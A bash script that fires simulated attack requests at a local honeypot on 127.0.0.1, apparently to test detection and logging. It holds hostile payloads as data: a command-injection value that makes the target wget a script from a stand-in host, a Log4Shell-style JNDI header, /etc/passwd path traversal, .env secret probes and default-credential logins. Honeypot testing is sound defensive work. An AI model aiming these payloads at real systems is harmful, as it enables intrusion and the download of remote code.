#!/usr/bin/env bash
# Sends typical attacker traffic to YOUR local honeypot only.
# Every target is hard-coded to 127.0.0.1; this script cannot hit anything else.
set -euo pipefail
HTTP=http://127.0.0.1:${HONEYPOT_HTTP_PORT:-8081}
SSH_PORT=${HONEYPOT_SSH_PORT:-2222}

step() { printf '%-34s' "$1"; }

step "1. Probe for secrets (/.env)";      curl -s -o /dev/null -w '%{http_code}\n' "$HTTP/.env"
step "2. Probe WordPress login";          curl -s -o /dev/null -w '%{http_code}\n' "$HTTP/wp-login.php"
step "3. Default credentials";            curl -s -o /dev/null -w '%{http_code}\n' -d 'username=admin&password=admin' "$HTTP/login"
step "4. Command injection";              curl -s -o /dev/null -w '%{http_code}\n' "$HTTP/cgi-bin/ping?ip=1.1.1.1;wget%20http://203.0.113.10/x.sh"
step "5. Path traversal";                 curl -s -o /dev/null -w '%{http_code}\n' --path-as-is "$HTTP/static/../../etc/passwd"
step "6. Log4Shell-style header";         curl -s -o /dev/null -w '%{http_code}\n' -A '${jndi:ldap://203.0.113.10/a}' "$HTTP/"
step "7. SSH banner grab";                (nc -w 2 127.0.0.1 "$SSH_PORT" </dev/null || true) | head -1
step "8. SSH login (no credentials)";     ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
                                            -o IdentitiesOnly=yes -o IdentityFile=/dev/null -p "$SSH_PORT" root@127.0.0.1 true 2>&1 | tail -1 || true
echo
echo "For a password attempt, run by hand: ssh -o UserKnownHostsFile=/dev/null -p $SSH_PORT root@127.0.0.1"
